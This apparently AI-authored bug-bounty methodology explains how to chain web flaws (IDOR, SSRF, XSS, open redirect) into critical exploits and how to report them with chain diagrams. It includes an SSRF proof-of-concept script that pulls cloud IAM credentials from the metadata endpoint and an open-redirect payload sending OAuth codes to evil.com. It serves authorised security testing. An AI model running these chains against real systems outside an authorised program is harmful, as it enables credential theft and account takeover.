# A→B→C Bug Chaining Methodology

**Category:** Methodology
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: Exploitation of chained vulns must stay within program limits; no data exfiltration beyond proof-of-concept.
- Legal note: [Reference the program's exploitation policy]

## 2. Overview
High-impact bug bounty findings rarely come from isolated vulnerabilities. The A→B→C signal chaining methodology identifies and connects multiple low/medium severity issues into a critical exploit chain. Following the Cluster Hunt Protocol, an agent confirms a vulnerability (A), maps its siblings (A'), tests lateral connections, chains them into a coherent attack, quantifies the combined impact, and reports with a chain diagram. Common patterns include IDOR→PUT/DELETE, SSRF→cloud metadata→RCE, XSS→session hijack→ATO, open redirect→OAuth token theft, and S3 bucket read→JS analysis→credential discovery.

## 3. Required Tools & Versions

| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| httpx | v1.3.0 | `go install github.com/projectdiscovery/httpx/cmd/httpx@latest` | [GitHub](https://github.com/projectdiscovery/httpx) |
| curl | v7.88 | `apt install curl` | [curl.se](https://curl.se/) |
| jq | v1.6 | `apt install jq` | [GitHub](https://github.com/jqlang/jq) |
| nuclei | v3.0.0 | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` | [GitHub](https://github.com/projectdiscovery/nuclei) |

## 4. Step-by-Step Procedure

### Cluster Hunt Protocol (6 Steps)

1. **Confirm Vulnerability A**
   - Identify and prove the first bug (e.g., XSS on profile page, SSRF on file fetch, IDOR on user endpoint)
   - Document exact request/response, parameters, and preconditions
   ```bash
   curl -s -X GET "https://target.com/api/users/1337/profile" \
     -H "Cookie: session=***" | jq '.email'
   # If email belongs to another user → IDOR confirmed
   ```

2. **Map Siblings (A')**
   - Search for related endpoints that share the same vulnerability class or affected component
   - Use httpx to probe adjacent API paths, check for similar IDORs, CSRF-lacking endpoints, etc.
   ```bash
   httpx -l user_endpoints.txt -sc -td -fr -o sibling_discovery.txt
   ```

3. **Test Lateral Connections**
   - For each confirmed A and sibling A', test if they can be chained
   - Common pattern: A (information disclosure) → B (authenticated action) → C (privilege escalation)
   ```bash
   # Example: SSRF → Cloud metadata → RCE chain
   # Step 1: SSRF in file upload
   curl -s "https://target.com/api/upload?url=http://169.254.169.254/latest/meta-data/"
   # Step 2: Extract IAM role from metadata
   curl -s "https://target.com/api/upload?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
   # Step 3: Use temporary keys to access cloud resources
   ```

4. **Build the Chain (A → B → C)**
   - Combine steps into a single reproducible PoC script
   - Document dependencies (must be authenticated, must have specific cookie, must use specific User-Agent)
   ```bash
   # Chain PoC skeleton
   #!/bin/bash
   # 1. Trigger SSRF to get cloud metadata
   IAM_ROLE=$(curl -s "https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/" | xargs)
   # 2. Extract temporary credentials
   CREDS=$(curl -s "https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/$IAM_ROLE")
   # 3. Use creds for cloud access
   AWS_ACCESS_KEY_ID=$(echo $CREDS | jq -r '.AccessKeyId')
   AWS_SECRET_ACCESS_KEY=$(echo $CREDS | jq -r '.SecretAccessKey')
   AWS_SESSION_TOKEN=$(echo $CREDS | jq -r '.Token')
   aws s3 ls --profile exploited
   ```

5. **Quantify Chain Impact**
   - Calculate combined CVSS: adjust for chain complexity, per-requisites, likelihood
   - Document blast radius (number of users affected, data volume exposed, persistence)

6. **Report with Chain Diagram**
   ```
   A [IDOR on /api/users/:id/profile]
   |
   +→ A' [IDOR on /api/users/:id/settings]
   |
   +→ B [CSRF-lacking PUT /api/users/:id/email]
   |
   +→ C [Account Takeover via password reset to attacker email]
   ```

### Known Chain Patterns

| Pattern | A (Entry) | B (Pivot) | C (Impact) |
|---------|-----------|-----------|------------|
| IDOR→PUT/DELETE | IDOR in GET endpoint | Missing auth on PUT/DELETE | Unauthorized data modification/deletion |
| SSRF→Metadata→RCE | SSRF in file fetch | Cloud metadata endpoint | Cloud IAM key extraction → full cloud compromise |
| XSS→Session→ATO | Stored XSS on profile | Session theft via document.cookie | Full account takeover |
| Open Redirect→OAuth | Open redirect in OAuth callback | Steal OAuth `code` param | Victim OAuth token theft |
| S3→JS→Secrets | Public S3 bucket listing | JS analysis of bundled app | Hardcoded API keys in JS |

> **Tip:** Not every A connects to a B. If sibling testing yields no chainable endpoints after 1 hour, log the finding as a standalone and move on. The Chain Required Table (Rule-10) mandates that chained findings include a visual chain diagram in the report.

## 5. Verification & Validation

- **Per-step validation:** Each link in the chain must be independently reproducible. Run the PoC three times with fresh sessions.
- **Blast radius calculation:** "This chain affects 500,000 users because any user can be targeted by the open redirect, and the OAuth token grants access to all Google Workspace apps."
- **Sample output (redacted):**
  ```
  CHAIN: Open Redirect → OAuth Token Theft → Google Workspace ATO
  Step 1: Redirect sent via /auth/callback?redirect_uri=https://evil.com%2Fsteal
  Step 2: OAuth code intercepted: 4/0AX4Xf***REDACTED***
  Step 3: Token exchanged → access to victim's Gmail, Drive, Calendar
  Severity: Critical (9.6)
  ```

## 6. Impact Assessment

- **CWE:** Varies by chain — CWE-639 (IDOR), CWE-918 (SSRF), CWE-79 (XSS), CWE-601 (Open Redirect)
- **CVSS v3.1:** 6.5–10.0 (Medium–Critical) — combined chain typically scores 3+ points higher than the highest individual CVSS
- **Real-world consequences:** Complete account takeover, data breach, lateral movement through cloud infrastructure, service disruption

## 7. Mitigation & Defense Recommendations

- **Short-term:** To break chains, fix the entry-point vulnerability (A). Chaining a single missing permission check is usually the shortest path to remediation.
- **Long-term:** Implement defense-in-depth: proper authorization on every endpoint, input validation, CORS/CSRF tokens, SSRF protection via allowlists, and Content Security Policy headers.

## 8. Rule Mapping

| Internal Rule ID | Description |
|------------------|-------------|
| Rule-6.11 | A→B SIGNAL METHOD — when you find an A (vulnerability signal), immediately map siblings (A') and test for B (chainable pivot) before increasing depth |
| Rule-10 | CHAIN REQUIRED TABLE — any report involving a chain of two or more vulnerabilities MUST include a chain diagram table showing A → B → C flow with impact at each step |

## 9. References

[^1]: Internal bug-bounty/SKILL.md methodology — cluster hunt protocol and chain patterns (accessed 2026-07-06)
[^2]: projectdiscovery/nuclei — https://github.com/projectdiscovery/nuclei (accessed 2026-07-06)
[^3]: OWASP Chain Testing — https://owasp.org/www-project-web-security-testing-guide/ (accessed 2026-07-06)
